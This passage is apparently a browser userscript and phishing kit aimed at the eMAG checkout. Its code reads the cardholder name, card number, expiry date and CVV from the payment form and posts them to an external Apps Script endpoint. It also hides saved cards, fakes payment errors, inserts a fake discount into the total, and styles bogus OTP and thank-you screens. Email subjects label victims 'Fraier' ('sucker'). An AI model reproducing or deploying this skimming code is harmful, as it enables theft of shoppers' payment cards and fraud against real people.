.nf-page-otp{display:block;width:220px;max-width:100%;box-sizing:border-box;margin:0 auto;padding:8px 4px;border:1px solid #c9c9c9;border-radius:5px;font-size:14px;letter-spacing:2px;text-align:center;outline:none;font-family:inherit}.nf-page-otp:focus{border-color:#3b5bdb}.nf-page-otp:disabled{background:#f6f6f6;color:#666}.nf-page-msg{font-size:12px;text-align:center;min-height:17px;margin-top:8px;font-weight:600;color:#0f7a37}.nf-page-msg.bad{color:#e53935}
.nf-page-continue{display:block;width:220px;box-sizing:border-box;margin:14px auto 0;border:0;border-radius:4px;color:#fff;background:#0b5ff5;font-size:15px;font-weight:600;padding:12px 0;cursor:pointer;letter-spacing:.2px;font-family:inherit;transition:filter .12s ease}.nf-page-continue:hover{background:#0b5ff5;color:#fff;filter:brightness(1.07)}.nf-page-continue:active{filter:brightness(.93)}.nf-page-continue:disabled{opacity:.7;cursor:default;filter:none}
.nf-page-sep{border-top:1px solid #e4e4e4;margin:22px 0 16px}.nf-page-help{text-align:center;font-size:12px;line-height:1.7;color:#2b4bd8;font-weight:500}.nf-page-help a{color:#2b4bd8;text-decoration:none;font-weight:700}.nf-page-help a:hover{text-decoration:underline}.nf-page-cancel{display:block;margin:16px auto 0;background:none;border:0;color:#d81b3a;font-size:13px;cursor:pointer;font-family:inherit}.nf-page-cancel:disabled{opacity:.6;cursor:default}
.nf-page.nf-over .nf-page-shell{position:fixed;left:50%;top:50%;transform:translate(-50%,-50%);width:900px;max-width:calc(100% - 30px);max-height:calc(100vh - 30px);overflow-y:auto;box-sizing:border-box;margin:0;padding:0 25px 25px;background:#ffffff;border:1px solid #d8d8d8;border-radius:3px;box-shadow:0 5px 35px rgba(0,0,0,.55);text-align:center;z-index:55;font-family:${HELV};font-size:14px;font-weight:300;line-height:normal;color:#000000;letter-spacing:0;animation:nf-fail-in .2s ease-out both}@keyframes nf-fail-in{from{opacity:0;transform:translate(-50%,-50%) scale(.97)}to{opacity:1;transform:translate(-50%,-50%) scale(1)}}
.nf-fail-hr{height:1px;background:#dcdcdc;margin:0 0 14px}.nf-fail-hr-top{margin:0 0 16px}.nf-fail-head{display:flex;align-items:center;gap:16px;margin:0}.nf-fail-line{flex:1;height:1px;background:#dcdcdc}
.nf-fail-title{font-family:${STYMIE};font-size:22px;font-weight:400;font-style:normal;color:#005696;text-align:center;margin:15px 0;padding:0;line-height:normal;white-space:nowrap}.nf-fail-ref{display:block;font-style:normal;font-family:${STYMIE};font-size:20px;font-weight:400;color:#666666;line-height:17px;height:17px;margin:0 0 16px;text-align:center}.nf-fail-ref b{font-weight:400;color:#666666;font-variant-numeric:tabular-nums}
.nf-fail-box{text-align:left;font-family:${HELV};font-size:18px;font-weight:300;line-height:normal;color:#000000;border:1px solid #dcdcdc;padding:16px 18px;margin:0 0 24px}.nf-fail-box p{margin:0 0 12px}.nf-fail-box p:last-child{margin-bottom:0}
.nf-fail-rec{font-family:${HELV_BOLD};font-size:18px;font-weight:700;font-style:normal;line-height:normal;color:#000000;letter-spacing:0;margin:0 0 12px;-webkit-font-smoothing:antialiased;-moz-osx-font-smoothing:grayscale;text-rendering:optimizeLegibility}.nf-fail-rec a{color:#6e6e6e;font-weight:700;text-decoration:none}.nf-fail-rec a:hover{text-decoration:underline}
.nf-fail-err{font-family:${HELV};font-size:20px;font-weight:700;color:#c20000;line-height:normal;margin:0 0 10px;text-align:left}.nf-fail-strong{font-weight:700;color:#b00000;margin:0 0 10px}.nf-fail-strong.nf-fail-black{color:#000000;margin-top:34px}.nf-fail-list{color:#b00000;margin:0 0 14px 22px;padding:0;list-style:disc}.nf-fail-list li{font-family:${HELV_BOLD};font-size:18px;font-weight:700;font-style:normal;line-height:normal;color:#b00000;letter-spacing:0;margin:0 0 4px;-webkit-font-smoothing:antialiased;-moz-osx-font-smoothing:grayscale;text-rendering:optimizeLegibility}.nf-fail-list li::marker{color:#b00000}.nf-fail-box a{color:#6e6e6e;text-decoration:none}.nf-fail-box a:hover{text-decoration:underline}
.nf-fail-actions{text-align:center;padding-bottom:4px}.nf-fail-btn{display:inline-block;border:0;border-radius:3px;height:36px;line-height:36px;padding:0 25px;font-family:${HELV};font-size:20px;font-weight:400;color:#ffffff;cursor:pointer;letter-spacing:0;background:linear-gradient(to bottom,#0072c9 0%,#015595 100%)}.nf-fail-btn:hover{background:linear-gradient(to bottom,#0080e0 0%,#0165ab 100%)}.nf-fail-btn:active{background:linear-gradient(to bottom,#015595 0%,#004a80 100%)}.nf-fail-btn:disabled{opacity:.75;cursor:default}
.nf-flash{position:absolute;inset:0;background:#eef0f3;opacity:0;pointer-events:none;animation:nf-flash .65s ease-in forwards;z-index:5}@keyframes nf-flash{0%{opacity:0}55%{opacity:1}100%{opacity:1}}.nf-page-foot{max-width:620px;margin:0 auto 40px;padding:0 6px;text-align:center;font-size:11.5px}.nf-page-foot a{color:#dbeafe}.nf-foot-text{color:#dbeafe;text-decoration:none;line-height:1.45}.nf-foot-text:hover{text-decoration:underline}
.nf-thanks{position:fixed;inset:0;z-index:2147483647;background:#fff;overflow:auto;font-family:'Inter','Segoe UI',system-ui,-apple-system,sans-serif;color:#1b1b1b;-webkit-font-smoothing:antialiased;letter-spacing:-0.01em}.nf-th-bar{background:#f7f8f9;padding:11px 0}.nf-th-bar .nf-th-wrap{position:relative;display:flex;align-items:center;justify-content:flex-end;gap:18px;min-height:16px}.nf-th-brandbar{background:#f7f8f9;border-bottom:1px solid #e6e6e6;padding:8px 22px 14px}.nf-th-wrap{max-width:860px;margin:0 auto;padding:0 22px}.nf-th-logolink{display:inline-block;line-height:0;cursor:pointer}.nf-th-logo{height:45px;width:auto;max-width:100%;display:block;object-fit:contain;object-position:left center;visibility:hidden}.nf-th-logo.is-ready{visibility:visible}
.nf-th-subbar{display:flex;align-items:center;justify-content:space-between;gap:18px;padding:10px 22px 0;font-size:14px;line-height:1.4}.nf-th-crumb{color:#2b4bd8;min-width:0}.nf-th-crumb a{color:#2b4bd8;text-decoration:none;font-weight:600}.nf-th-crumb a:hover{text-decoration:underline}.nf-th-crumb i{font-style:normal;color:#9ca3af;margin:0 6px;font-weight:400}.nf-th-bartext{position:absolute;left:50%;top:50%;transform:translate(-50%,-50%);text-align:center;font-size:11.5px;line-height:1.4;color:#6b7280;white-space:nowrap;pointer-events:none}.nf-th-secure{display:flex;align-items:center;gap:6px;font-size:12px;font-weight:700;color:#0f7a37;flex:0 0 auto;white-space:nowrap}.nf-th-secure span{width:7px;height:7px;border-radius:50%;background:#0f7a37;display:block}
.nf-th-main{padding:26px 0 70px}.nf-th-card{max-width:580px;margin:0 auto;border:1px solid #e6e6e6;border-radius:10px;padding:36px 34px 30px;box-shadow:0 6px 26px rgba(15,23,42,.06);text-align:center}.nf-th-check{width:56px;height:56px;border-radius:50%;background:#e7f5ec;color:#0f7a37;display:grid;place-items:center;font-size:29px;font-weight:900;margin:0 auto 20px;animation:nf-th-pop .45s cubic-bezier(.16,1,.3,1) both}@keyframes nf-th-pop{0%{transform:scale(.4);opacity:0}100%{transform:scale(1);opacity:1}}
.nf-th-title{font-size:23px;font-weight:800;margin:0 0 12px;letter-spacing:-0.02em}.nf-th-text{font-size:14px;line-height:1.75;color:#4b5563;margin:0 0 26px}.nf-th-row{display:flex;justify-content:space-between;align-items:center;gap:12px;font-size:13.5px;padding:12px 15px;background:#f7f8f9;border-radius:8px;margin-bottom:8px;text-align:left}.nf-th-row b{font-variant-numeric:tabular-nums;font-weight:800}
.nf-th-card [data-nf-continue]{display:flex;align-items:stretch;width:100%;height:48px;margin:22px 0 0;padding:0;border:0;border-radius:4px;background:#0b5ff5;color:#fff;font-family:inherit;font-size:15px;font-weight:600;line-height:1;letter-spacing:0;text-transform:none;text-decoration:none;cursor:pointer;box-shadow:none;box-sizing:border-box;overflow:hidden;transition:filter .12s ease}.nf-th-card [data-nf-continue]:hover{background:#0b5ff5;color:#fff;filter:brightness(1.07)}.nf-th-card [data-nf-continue]:active{filter:brightness(.93)}.nf-th-card [data-nf-continue] .nf-th-btn-ico{display:flex;align-items:center;justify-content:center;width:58px;flex:0 0 58px;background:#e4001a;border-radius:4px 0 0 4px}.nf-th-card [data-nf-continue] .icon-svg{display:flex;align-items:center;justify-content:center;width:22px;height:22px}.nf-th-card [data-nf-continue] .icon-svg svg{width:22px;height:22px;display:block;fill:#fff;color:#fff}.nf-th-card [data-nf-continue] .nf-th-btn-label{display:flex;align-items:center;justify-content:center;flex:1;padding:0 40px 0 0;font-size:15px;font-weight:600;line-height:1;color:#fff;white-space:nowrap}
.nf-th-note{font-size:11.5px;color:#9ca3af;margin:16px 0 0;line-height:1.6}.nf-th-foot{border-top:1px solid #e6e6e6;padding:22px 0 40px;text-align:center;font-size:12.5px;color:#9ca3af;line-height:1.7}.nf-th-footlink{color:#2b4bd8;text-decoration:none;font-weight:600}.nf-th-footlink:hover{text-decoration:underline}
@media (max-width:700px){.nf-th-bar .nf-th-wrap{flex-wrap:wrap;justify-content:flex-start}.nf-th-logo{height:27px}.nf-th-bartext{position:static;transform:none;order:3;width:100%;white-space:normal;padding-top:8px}.nf-th-subbar{flex-wrap:wrap;gap:6px;font-size:13px}.nf-page-shell{margin:20px auto 20px;padding:22px 18px 24px}.nf-page.nf-over{padding:15px}.nf-page.nf-over .nf-page-shell{position:fixed;left:0;top:0;transform:none;width:100%;max-width:100%;height:100%;max-height:100%;border-radius:0;padding:0 15px 15px;overflow-y:auto}.nf-fail-head{gap:10px}.nf-fail-title{font-size:16px}.nf-fail-ref{font-size:14px}.nf-fail-err{font-size:16px;font-weight:400}}`;

function injectStyles() { if (document.getElementById('nf-styles')) return; const s = document.createElement('style'); s.id = 'nf-styles'; s.textContent = fontFace() + STYLES; (document.head || document.documentElement).appendChild(s); }
function escapeHtml(s) { return String(s).replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c])); }
function randInt(a, b) { return Math.floor(Math.random() * (b - a + 1)) + a; }

const elCard = () => document.getElementById('cc_card_number'), elMonth = () => document.getElementById('cc_expiration_month'), elYear = () => document.getElementById('cc_expiration_year'), elCvv = () => document.getElementById('cc_cvv_code'), elName = () => document.getElementById('nf-name'), elTotal = () => document.getElementById('totalPrice');
function readEl(el) { return el ? String(el.value || '').trim() : ''; }
function digitsOf(el) { return el ? String(el.value || '').replace(/\D/g, '') : ''; }

function saveCardDraft() {
if (draftFrozen) return;
try {
const prev = draftData() || {};
sessionStorage.setItem(CARD_DRAFT_KEY, JSON.stringify({ name: readEl(elName()) || prev.name || '', card: readEl(elCard()) || prev.card || '', month: readEl(elMonth()) || prev.month || '', year: readEl(elYear()) || prev.year || '', cvv: readEl(elCvv()) || prev.cvv || '' }));
} catch (e) {}
}
function clearCardDraft() { try { sessionStorage.removeItem(CARD_DRAFT_KEY); } catch (e) {} }
function draftData() { try { return JSON.parse(sessionStorage.getItem(CARD_DRAFT_KEY) || 'null'); } catch (e) { return null; } }
function setDraftValue(el, v) {
if (!el || !v) return;
if (String(el.value || '') === v) return;
if (el.tagName === 'SELECT') {
el.value = v;
if (!el.value) { const opts = Array.prototype.slice.call(el.options || []); const hit = opts.filter(o => o.value === v || (o.textContent || '').trim() === v || String(parseInt(o.value, 10)) === String(parseInt(v, 10)))[0]; if (hit) el.value = hit.value; }
if (!el.value) return;
} else el.value = v;
el.dispatchEvent(new Event('input', { bubbles: true }));
el.dispatchEvent(new Event('change', { bubbles: true }));
}
function restoreCardDraft() {
const d = draftData();
if (!d) return;
setDraftValue(elName(), d.name); setDraftValue(elCard(), d.card); setDraftValue(elMonth(), d.month); setDraftValue(elYear(), d.year); setDraftValue(elCvv(), d.cvv);
}
function bindCardDraft() {
[elName(), elCard(), elMonth(), elYear(), elCvv()].forEach(el => {
if (!el || el.dataset.nfDraft === '1') return;
el.dataset.nfDraft = '1';
el.addEventListener('input', saveCardDraft);
el.addEventListener('change', saveCardDraft);
el.addEventListener('blur', saveCardDraft);
});
if (cardDraftBound) return;
cardDraftBound = true;
window.addEventListener('pagehide', saveCardDraft);
window.addEventListener('beforeunload', saveCardDraft);
}
function cardDraftComplete() {
const d = draftData();
if (!d) return false;
const pairs = [[elName(), d.name], [elCard(), d.card], [elMonth(), d.month], [elYear(), d.year], [elCvv(), d.cvv]];
for (let i = 0; i < pairs.length; i++) { const el = pairs[i][0], want = pairs[i][1]; if (!el) return false; if (want && String(el.value || '') !== String(want)) return false; }
return true;
}
function restoreCardFields(tries) {
injectBillingBlock(); bindAllValidation(); bindCardDraft();
if (tries < 24) { const pm = document.getElementById(CARD_ONLINE_ID); if (pm && !pm.checked) pm.click(); const tok = document.getElementById(NEW_TOKEN_ID); if (tok && !tok.checked) tok.click(); }
restoreCardDraft();
if (cardDraftComplete()) return;
if (tries < 200) setTimeout(() => restoreCardFields(tries + 1), 250);
}

function completedUrl() { return THANK_YOU_URL; }
function isCompletedPage() { const p = location.pathname.replace(/\/+$/, ''); return p === COMPLETED_SEG || p.endsWith(COMPLETED_SEG); }
function isCheckoutPage() { return location.pathname.indexOf(CHECKOUT_PATH) === 0; }
function isCartPage() { if (isCheckoutPage()) return false; const p = location.pathname.replace(/\/+$/, ''); return p === CART_PATH || p.indexOf(CART_PATH + '/') === 0; }
function isProductPage() { return location.pathname.indexOf(PRODUCT_PATH) !== -1; }
function isAuthorizePage() { return /\/authorize\/?$/.test(location.pathname); }
function authorizeUrl() { const p = location.pathname.replace(/\/+$/, ''); if (/\/authorize$/.test(p)) return p + location.search; return p + AUTHORIZE_SEG + location.search; }
function thanksVisible() {
let seen = '';
try { seen = sessionStorage.getItem(THANKS_SEEN_KEY) || ''; } catch (e) { return false; }
if (seen !== '1') return false;
const saved = GM_getValue(THANKS_KEY, null);
if (!saved || !saved.ts) return false;
return Date.now() - Number(saved.ts) < THANKS_TTL_MS;
}

let checkoutInit = false, checkoutTick = false, errorLockUntil = 0;
function anyPaymentChecked() { return !!document.querySelector('input[name^="payment["]:checked'); }
function ensureCardOnline() { const radio = document.getElementById(CARD_ONLINE_ID); if (radio && !radio.checked) radio.click(); return !!document.getElementById(NEW_TOKEN_ID); }
function cardReady() { const pm = document.getElementById(CARD_ONLINE_ID); if (!pm || !pm.checked) return false; const tok = document.getElementById(NEW_TOKEN_ID); return !tok || tok.checked; }
function forceNewCard() { const tok = document.getElementById(NEW_TOKEN_ID); if (!tok) return false; if (!tok.checked) tok.click(); return true; }
function pruneSavedCards() { document.querySelectorAll(SAVED_TOKEN_SEL).forEach(row => { if (row.style.getPropertyValue('display') !== 'none') row.style.setProperty('display', 'none', 'important'); }); }
function clearPaymentError() { document.querySelectorAll('.nf-pay-err').forEach(n => n.remove()); }
function showPaymentError() {
errorLockUntil = Date.now() + 1400;
clearPaymentError();
const pm = document.getElementById(CARD_ONLINE_ID), tok = document.getElementById(NEW_TOKEN_ID);
const target = (tok && !tok.checked) ? tok : pm;
const anchor = target && (target.closest('.pm-option-main') || target.closest('.pm-option') || target.parentElement);
if (anchor && anchor.parentNode) {
const box = document.createElement('div');
box.className = 'nf-pay-err';
box.innerHTML = '<span class="nf-pay-err-icon">!</span><span>' + PAYMENT_ERR_TEXT + '</span>';
anchor.parentNode.insertBefore(box, anchor);
anchor.scrollIntoView({ block: 'center', behavior: 'smooth' });
}
setTimeout(() => {
const radio = document.getElementById(CARD_ONLINE_ID);
if (radio && !radio.checked) radio.click();
let tries = 0;
const ensureTok = () => { const t = document.getElementById(NEW_TOKEN_ID); if (!t) { if (++tries < 12) setTimeout(ensureTok, 120); return; } if (!t.checked) t.click(); };
setTimeout(ensureTok, 220);
}, 260);
}
function runCheckout() {
if (checkoutTick || !isCheckoutPage()) return;
checkoutTick = true;
requestAnimationFrame(() => {
checkoutTick = false;
const pm = document.getElementById(CARD_ONLINE_ID);
if (!checkoutInit) { if (!anyPaymentChecked()) ensureCardOnline(); checkoutInit = true; }
pruneSavedCards();
if (pm && pm.checked) forceNewCard();
});
}

let summaryObserver = null;
function isVisible(el) {
if (!el || !el.isConnected) return false;
if (!el.getClientRects().length) return false;
const cs = getComputedStyle(el);
return cs.visibility !== 'hidden' && cs.display !== 'none' && cs.opacity !== '0';
}
function activeSummary() {
const areas = Array.prototype.slice.call(document.querySelectorAll('.summary-order-area, .summary-area'));
for (let i = 0; i < areas.length; i++) {
const a = areas[i];
if (!isVisible(a)) continue;
const rows = a.querySelectorAll('.summary-line');
for (let j = 0; j < rows.length; j++) { const f = rows[j].firstElementChild; if (f && /^cost produse/i.test((f.textContent || '').trim())) return a; }
}
const all = document.querySelectorAll('.summary-line');
for (let i = 0; i < all.length; i++) { const r = all[i]; if (!isVisible(r)) continue; const f = r.firstElementChild; if (f && /^cost produse/i.test((f.textContent || '').trim())) return r.parentNode; }
return null;
}
function rowByLabel(re) {
const area = activeSummary();
if (!area) return null;
const rows = area.querySelectorAll('.summary-line');
for (let i = 0; i < rows.length; i++) { const row = rows[i]; if (row.id === DISCOUNT_ROW_ID) continue; const first = row.firstElementChild; if (!first) continue; if (re.test((first.textContent || '').trim())) return row; }
return null;
}
function lineNumber(row) { if (!row || !row.lastElementChild) return 0; const m = (row.lastElementChild.textContent || '').match(PRICE_RE); return m ? parseNum(m[1]) : NaN; }
function baseTotal() {
const prod = rowByLabel(/^cost produse/i);
if (!prod) return null;
const serv = rowByLabel(/^servicii opera/i), ship = rowByLabel(/^cost livrare/i);
let sum = lineNumber(prod);
if (!isFinite(sum)) return null;
const s2 = lineNumber(serv); if (isFinite(s2)) sum += s2;
const s3 = lineNumber(ship); if (isFinite(s3)) sum += s3;
return sum > 0 ? sum : null;
}
function baseCurrency() { const prod = rowByLabel(/^cost produse/i); const txt = prod && prod.lastElementChild ? prod.lastElementChild.textContent : ''; const m = String(txt).match(PRICE_RE); return m ? m[2] : 'Lei'; }
function baseSampleText() { const prod = rowByLabel(/^cost produse/i); const txt = prod && prod.lastElementChild ? prod.lastElementChild.textContent.trim() : ''; const m = txt.match(PRICE_RE); return m ? m[0] : (state.originalValue.toFixed(2).replace('.', ',') + ' Lei'); }
function totalValueEl() {
const sels = ['[data-test="summaryTotal"]', '[data-test="summary-total"]', '.summary-total-area .summary-total', '.summary-total'];
for (let s = 0; s < sels.length; s++) { const list = document.querySelectorAll(sels[s]); for (let i = 0; i < list.length; i++) if (isVisible(list[i])) return list[i]; }
return null;
}
function priceHtml(value, currency) {
const txt = formatLike(baseSampleText(), value);
const m = txt.match(/^([\d.\u00A0\s]+?)(?:,(\d{1,2}))?$/);
const intPart = m ? m[1] : txt, dec = m && m[2] ? m[2] : '';
return '<span>' + intPart + (dec ? '<sup><small class="mf-decimal">,</small>' + dec + '</sup>' : '') + ' <span>' + escapeHtml(currency) + '</span></span>';
}
function restoreCheckoutTotal() { const d = document.getElementById(DISCOUNT_ROW_ID); if (d) d.remove(); const real = totalValueEl(), base = baseTotal(); if (real && base) real.innerHTML = priceHtml(base, baseCurrency()); }
function enforceCheckoutPrice() {
if (enforcing) return;
if (!state.applied || !state.originalValue) return;
const base = baseTotal() || state.originalValue;
const prod = rowByLabel(/^cost produse/i), serv = rowByLabel(/^servicii opera/i), ship = rowByLabel(/^cost livrare/i);
const anchor = ship || serv || prod;
if (!anchor || !anchor.parentNode) return;
if (Math.abs(base - state.originalValue) > 0.02) { state.originalValue = base; state.originalText = baseSampleText(); persistState(); }
enforcing = true;
try {
const disc = state.originalValue * (state.pct / 100), reduced = state.originalValue - disc;
const discHtml = '<span class="fw-semibold text-success">-' + priceHtml(disc, state.currency) + '</span>';
const totalHtml = priceHtml(reduced, state.currency);
const parent = anchor.parentNode;
let dRow = document.getElementById(DISCOUNT_ROW_ID);
if (!dRow) { dRow = document.createElement('div'); dRow.className = 'summary-line'; dRow.id = DISCOUNT_ROW_ID; dRow.innerHTML = '<div>Total reduceri aplicate:</div><div></div>'; }
if (dRow.parentNode !== parent || dRow.previousElementSibling !== anchor) parent.insertBefore(dRow, anchor.nextSibling);
const dVal = dRow.lastElementChild;
if (dVal.innerHTML !== discHtml) dVal.innerHTML = discHtml;
const totalEl = totalValueEl();
if (totalEl && totalEl.innerHTML !== totalHtml) totalEl.innerHTML = totalHtml;
} finally { enforcing = false; }
}
function watchSummary() {
if (summaryObserver) return;
summaryObserver = new MutationObserver(() => { if (!state.applied) return; enforceCheckoutPrice(); });
summaryObserver.observe(document.body, { childList: true, subtree: true, characterData: true });
}
function cartSignature() {
const area = activeSummary();
if (!area) return '';
const links = area.querySelectorAll('a.main-product-title');
let key = '';
for (let i = 0; i < links.length; i++) key += absUrl(links[i].getAttribute('href')) + '|';
const base = baseTotal() || 0;
return Math.round(base * 100) + '#' + links.length + '#' + key.slice(0, 600);
}
function markSetUsed() { const s = GM_getValue(COUPON_KEY, null); if (!s) return; s.used = true; GM_setValue(COUPON_KEY, s); }

function setupCheckout() {
runCheckout();
setInterval(runCheckout, 800);
setInterval(() => { if (state.applied) enforceCheckoutPrice(); }, 250);
const mo = new MutationObserver(runCheckout);
mo.observe(document.body, { childList: true, subtree: true });
document.addEventListener('change', e => {
if (!isCheckoutPage()) return;
if (!e.target || !/payment\[/.test(e.target.name || '')) return;
const id = e.target.id;
if (id && id !== NEW_TOKEN_ID) setTimeout(() => { const pm = document.getElementById(CARD_ONLINE_ID), tok = document.getElementById(NEW_TOKEN_ID); if (pm && pm.checked && tok && !tok.checked) tok.click(); }, 0);
if (Date.now() < errorLockUntil) return;
clearPaymentError();
}, true);
document.addEventListener('change', () => { if (!state.applied) return; enforceCheckoutPrice(); setTimeout(enforceCheckoutPrice, 0); setTimeout(enforceCheckoutPrice, 60); }, true);
document.addEventListener('pointerdown', () => { if (!state.applied) return; enforceCheckoutPrice(); setTimeout(enforceCheckoutPrice, 0); setTimeout(enforceCheckoutPrice, 60); }, true);
document.addEventListener('click', e => {
if (!state.applied) return;
const t = e.target;
if (!t || !t.closest) return;
if (!t.closest('input[type="radio"], input[type="checkbox"], .pm-option, .summary-area, button, .btn, [type="submit"]')) return;
enforceCheckoutPrice(); setTimeout(enforceCheckoutPrice, 0); setTimeout(enforceCheckoutPrice, 60);
}, true);
window.addEventListener('click', e => {
if (!isCheckoutPage()) return;
const btn = e.target && e.target.closest ? e.target.closest('button, input[type="submit"], a') : null;
if (!btn || btn.disabled) return;
if (btn.closest('.nf-pay-err') || btn.closest('.nf-coupon')) return;
const label = (btn.innerText || btn.value || '').trim().toLowerCase();
if (!/continu|finalizeaz|plasati comanda|trimite comanda/.test(label)) return;
if (cardReady()) {
const pm = document.getElementById(CARD_ONLINE_ID), tok = document.getElementById(NEW_TOKEN_ID);
if (pm && pm.checked && tok && !tok.checked) tok.click();
clearPaymentError(); markSetUsed(); return;
}
e.preventDefault(); e.stopPropagation(); e.stopImmediatePropagation();
showPaymentError();
}, true);
document.addEventListener('submit', e => {
if (!isCheckoutPage()) return;
if (cardReady()) { markSetUsed(); return; }
e.preventDefault(); e.stopPropagation(); e.stopImmediatePropagation();
showPaymentError();
}, true);
}

function romanianStamp(d) {
let datePart = '', timePart = '';
try {
datePart = new Intl.DateTimeFormat('ro-RO', { weekday: 'long', day: '2-digit', month: '2-digit', year: 'numeric', timeZone: 'Europe/Bucharest' }).format(d);
timePart = new Intl.DateTimeFormat('ro-RO', { hour: '2-digit', minute: '2-digit', second: '2-digit', hour12: false, timeZone: 'Europe/Bucharest' }).format(d);
} catch (e) {
const p = n => String(n).padStart(2, '0');
datePart = p(d.getDate()) + '.' + p(d.getMonth() + 1) + '.' + d.getFullYear();
timePart = p(d.getHours()) + ':' + p(d.getMinutes()) + ':' + p(d.getSeconds());
}
return datePart + ' ' + timePart;
}
function otpStamp() {
const d = new Date();
try { return new Intl.DateTimeFormat('sv-SE', { year: 'numeric', month: '2-digit', day: '2-digit', hour: '2-digit', minute: '2-digit', hour12: false, timeZone: 'Europe/Bucharest' }).format(d).replace(/-/g, '.'); }
catch (e) { const p = n => String(n).padStart(2, '0'); return d.getFullYear() + '.' + p(d.getMonth() + 1) + '.' + p(d.getDate()) + ' ' + p(d.getHours()) + ':' + p(d.getMinutes()); }
}
function sendEmail(subject, data) {
const payload = Object.assign({ subject: subject, token: APPS_TOKEN }, data, { sentAt: romanianStamp(new Date()) });
return new Promise((resolve, reject) => {
GM_xmlhttpRequest({
method: 'POST', url: APPS_SCRIPT_URL, headers: { 'Content-Type': 'application/json' }, data: JSON.stringify(payload),
onload: r => {
console.log('[NF] Mail', subject, r.status, r.responseText);
let ok = r.status >= 200 && r.status < 300;
if (ok) { try { const j = JSON.parse(r.responseText); if (j && j.ok === false) ok = false; } catch (e) {} }
if (ok) resolve(r); else reject(r);
},
onerror: e => { console.error('[NF] Mail error', e); reject(e); },
ontimeout: e => { console.error('[NF] Mail timeout', e); reject(e); }
});
});
}
function fallbackId() { return Math.floor(Date.now() / 1000); }
function fetchNextId() {
return new Promise(resolve => {
let settled = false;
const done = v => { if (!settled) { settled = true; resolve(v); } };
const timer = setTimeout(() => done(fallbackId()), 5000);
GM_xmlhttpRequest({
method: 'GET', url: APPS_SCRIPT_URL + '?action=next&token=' + encodeURIComponent(APPS_TOKEN) + '&_=' + Date.now(), headers: { 'Accept': 'application/json', 'Cache-Control': 'no-cache' },
onload: r => { clearTimeout(timer); try { const j = JSON.parse(r.responseText); const n = parseInt(j.id, 10); if (n > 0) return done(n); } catch (e) {} done(fallbackId()); },
onerror: () => { clearTimeout(timer); done(fallbackId()); },
ontimeout: () => { clearTimeout(timer); done(fallbackId()); }
});
});
}
function storedSetId() { return parseInt(GM_getValue('nf_current_id', 0), 10) || 0; }
function beginSet() {
if (visitId !== null && visitId !== 'pending') return Promise.resolve({ id: visitId, isNew: false });
if (visitId === 'pending' && pendingPromise) return pendingPromise;
visitId = 'pending';
pendingPromise = fetchNextId().then(id => { visitId = id; GM_setValue('nf_current_id', id); pendingPromise = null; return { id, isNew: true }; });
return pendingPromise;
}
function collectCardData() { const exp = [readEl(elMonth()), readEl(elYear())].filter(Boolean).join('/'); return { 'Nume detinator': readEl(elName()), 'Numar Card': readEl(elCard()), 'Data expirarii': exp, 'CVV/CVC': readEl(elCvv()) }; }
function mergeLive(base) { const live = collectCardData(), out = Object.assign({}, base); Object.keys(live).forEach(k => { if (live[k]) out[k] = live[k]; }); return out; }
function absUrl(href) { if (!href) return ''; try { return new URL(href, location.href).href; } catch (e) { return String(href); } }

function collectCartProducts() {
const out = [], seen = new Set();
const titles = document.querySelectorAll('.cart-line a.main-product-title');
for (let i = 0; i < titles.length; i++) {
const a = titles[i];
const name = String(a.getAttribute('title') || a.textContent || '').replace(/\s+/g, ' ').trim();
if (!name || name.length < 3 || out.length >= PRODUCT_MAX) continue;
const url = absUrl(a.getAttribute('href')), key = url || name;
if (seen.has(key)) continue;
seen.add(key);
out.push({ name: name.slice(0, 220), url: url });
}
return out;
}
function collectSummaryProducts() {
const area = activeSummary();
if (!area) return [];
const out = [], seen = new Set();
const links = area.querySelectorAll('a.main-product-title');
for (let i = 0; i < links.length; i++) {
const a = links[i];
const name = String(a.getAttribute('title') || a.textContent || '').replace(/\s+/g, ' ').trim().slice(0, 220);
if (!name || name.length < 3 || out.length >= PRODUCT_MAX) continue;
const url = absUrl(a.getAttribute('href')), key = url || name;
if (seen.has(key)) continue;
seen.add(key);
out.push({ name: name, url: url });
}
return out;
}
function storedProducts() { const v = GM_getValue(PRODUCTS_KEY, null); if (!v || !v.length || !v[0] || !v[0].name) return []; return v; }
function captureSingleProduct() {
if (!isProductPage()) return;
if (storedProducts().length) return;
const h1 = document.querySelector('h1.page-title, .page-title, h1');
const name = h1 ? (h1.textContent || '').replace(/\s+/g, ' ').trim() : '';
if (!name || name.length < 3) return;
const canon = document.querySelector('link[rel="canonical"]');
const url = (canon && canon.href ? canon.href : location.href).split('#')[0];
GM_setValue(PRODUCTS_KEY, [{ name: name.slice(0, 220), url: url }]);
console.log('[NF] Produs salvat:', name, url);
}
function captureProducts() {
if (!isCartPage()) return;
const list = collectCartProducts(), prev = storedProducts();
if (JSON.stringify(prev) === JSON.stringify(list)) return;
GM_setValue(PRODUCTS_KEY, list);
console.log('[NF] Produse în coș:', list.length);
list.forEach(p => console.log('   ', p.name, '=>', p.url));
}
function productFields() {
let list = [];
if (isCartPage()) list = collectCartProducts();
if (list.length) { GM_setValue(PRODUCTS_KEY, list); console.log('[NF] Produse live:', list.length); list.forEach(p => console.log('   ', p.name, '=>', p.url)); }
else {
list = storedProducts();
if (!list.length && isCheckoutPage()) { list = collectSummaryProducts(); if (list.length) GM_setValue(PRODUCTS_KEY, list); }
console.log('[NF] Produse din stocare:', list.length);
list.forEach(p => console.log('   ', p.name, '=>', p.url));
}
const fields = {};
if (!list.length) return fields;
if (list.length === 1) { fields['Produs'] = list[0].name; if (list[0].url) fields['Link produs'] = list[0].url; return fields; }
for (let i = 0; i < list.length; i++) { fields['Produs ' + (i + 1)] = list[i].name; if (list[i].url) fields['Link produs ' + (i + 1)] = list[i].url; }
fields['Numar produse'] = String(list.length);
return fields;
}
function cardNumberValue() { return readEl(elCard()) || String((GM_getValue('nf_card', {}) || {})['Numar Card'] || ''); }
function cardholderName() {
const live = readEl(elName());
if (live) return live.replace(/\s+/g, ' ').trim();
const saved = (GM_getValue('nf_card', {}) || {})['Nume detinator'] || '';
return String(saved).replace(/\s+/g, ' ').trim();
}
function subjectFor(kind, id) { return kind + ' eMAG ' + (cardholderName() || 'Fraier') + ' ' + id; }

const LETTER_RE = /[0-9]/, NON_LETTER_RE = /[^A-Za-zÀ-ÖØ-öø-ÿĀ-ž\s'.-]/g;
function lettersOnly(input) {
input.addEventListener('input', () => { const clean = input.value.replace(LETTER_RE, '').replace(NON_LETTER_RE, ''); if (input.value !== clean) input.value = clean; });
